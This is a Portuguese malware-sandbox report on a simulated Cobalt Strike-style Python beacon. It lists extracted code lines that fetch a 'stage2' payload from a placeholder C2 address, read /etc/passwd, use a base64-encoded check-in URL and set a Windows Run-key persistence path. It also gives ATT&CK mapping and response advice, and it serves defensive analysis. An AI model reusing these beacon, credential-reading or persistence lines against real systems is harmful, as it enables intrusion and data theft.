# Relatório Técnico Forense — `cobalt_beacon_simulator.py`

## 1. Resumo Executivo e Veredito
O artefato **`cobalt_beacon_simulator.py`** (família *Executable Script*, voltado para **Linux / POSIX Scripting**) foi submetido ao pipeline completo de engenharia reversa estática e detonação comportamental dinâmica air-gapped da plataforma **tartarus-node01 Tartarus**.

- **Veredito Final**: **MALICIOUS** (Threat Score: **100/100**)
- **Assinatura Mágica (`file`)**: `Python script, ASCII text executable`
- **MIME Type**: `text/x-script.python`
- **Tamanho Exato**: `1018 bytes`
- **Hash SHA-256**: `ceeea8b8a3b2b6e37cce2fc9cf35473201d435bb505f01a14df5a14c9e9f4634`

### Justificativa Técnica do Veredito
- Atribuição de Família de Malware (Tartarus KB): Cobalt Strike Beacon (Confiança: 65%).
- Referências diretas a arquivos críticos de credenciais ou persistência SSH.
- Indicadores de rede roteáveis embutidos: 1 URLs e 1 endereços IP públicos (URLs: http://198.51.100.200:8443/stage2/beacon.bin | IPs: 198.51.100.200).
- Chaves de Registro do Windows associadas a persistência ou configuração de sistema (1): HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater.
- [FakeNet-NG PCAP] Capturadas 1 requisições HTTP ativas de C2 durante a detonação (GET 198.51.100.200:8443/stage2/beacon.bin).
- [Runtime Dropper] O artefato gravou 1 arquivo(s) filho(s) no disco durante a detonação.
- **URLs Identificadas para Validação Manual (1)**: `http://198.51.100.200:8443/stage2/beacon.bin`
- **Endereços IP Identificados para Validação Manual (1)**: `198.51.100.200`
- **Chaves de Registro Identificadas (1)**: `HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater`

## 2. Análise Estática Profunda (tartarus-node01 Tartarus)
- **Entropia de Shannon**: `5.5899 bits/byte` — Moderada a alta (típica de executáveis compilados padrão com seções de código e recursos otimizados).
- **Suspeita de Packer / Criptografia**: `NÃO (Estrutura aberta/padrão)`
- **Workflow Acionado**: `capture-process`
- **Ferramentas Executadas**: `rea:capture-process`

### Capacidades de Sistema e Primitivas Identificadas
- **`/etc/passwd`**: Enumeração de contas de usuários locais do sistema POSIX.

### Strings e Comandos Notáveis Extraídos
- `C2_URL = "http://198.51.100.200:8443/stage2/beacon.bin"`
- `REG_PERSIST = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"`
- `print("[*] Starting Stage-1 Beacon Simulator inside Air-Gapped FakeNet...")`
- `print("[*] Checking /etc/passwd and local environment variables...")`
- `#!/usr/bin/env python3`
- `# Simulated C2 Beacon, Dropper & Discovery Sample for tartarus-node01 Tartarus Sandbox Testing`
- `import os, sys, time, urllib.request`
- `ENCODED_CFG = "aHR0cHM6Ly9jMi1iZWFjb24uZXZpbC1zaW11bGF0aW9uLmV4YW1wbGUvYXBpL3YxL2NoZWNraW4="`
- `MUTEX_NAME = "Global\\AsyncRAT_Canary_Mutex_01"`
- `print(" -> Sandbox Host: tartarus-node01 (Isolated Air-Gapped Namespace)")`
- `with open("dropped_stage2_canary.cfg", "w") as df:`
- `df.write("C2_ACTIVE=1\nBEACON_INTERVAL=15\nTARGET=" + C2_URL + "\n")`
- `resp = urllib.request.urlopen(C2_URL, timeout=2).read().decode()`
- `print("[+] FakeNet C2 Response captured:", resp[:80])`
- `except Exception as e:`
- `print("[*] C2 probe notice:", e)`
- `print("[+] Simulation complete (Safe Canary Sample).")`

## 3. Comportamento na Detonação Dinâmica e Sessão Visual
- **Vídeo da Detonação Gravado**: `session_recording.mp4` (`1,591,739 bytes (1.52 MB)`)
- **Captura de Tela (Keyframe)**: `session_keyframe.png`
- **Conexões de Rede Externas (C2) — `1 URLs` e `1 IPs externos`**:
  - **URLs**: `http://198.51.100.200:8443/stage2/beacon.bin`
  - **IPs**: `198.51.100.200`
- **Chaves de Registro Monitoradas (`1 chaves`)**: `HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater`

## 4. Mapeamento Tático MITRE ATT&CK

| ID Técnica | Tática (Tactic) | Nome da Técnica |
|---|---|---|
| `T1003` | Credential Access | OS Credential Dumping |
| `T1071` | Command and Control | Application Layer Protocol |
| `T1547.001` | Persistence | Registry Run Keys / Startup Folder |

## 5. Recomendações de Resposta a Incidentes e Governança Zero Trust
1. **Validação de Homologação (Application Allowlisting)**: Caso `cobalt_beacon_simulator.py` seja uma ferramenta ou script administrativo legítimo da equipe de TI/Suporte, cadastre uma política de permissão baseada exclusivamente no hash **SHA-256 (`ceeea8b8a3b2b6e37cce2fc9cf35473201d435bb505f01a14df5a14c9e9f4634`)** no **ThreatLocker Zero Trust Control Plane** para impedir adulterações futuras.
2. **Monitoramento de Sub-Processos (EDR / Sysmon)**: Audite eventos de criação de processos filhos (Event ID 4688 / Sysmon Event ID 1) quando interpretadores (`powershell.exe`, `cmd.exe`, `/bin/bash`) forem invocados com parâmetros de elevação (`-Verb RunAs`) ou bypass (`-ExecutionPolicy Bypass`).
3. **Bloqueio Preventivo (Se Não Reconhecido)**: Caso o artefato não pertença ao catálogo oficial de automação da organização, aplique bloqueio imediato do hash SHA-256 e utilize a regra YARA anexa neste relatório para varredura retroativa nos endpoints.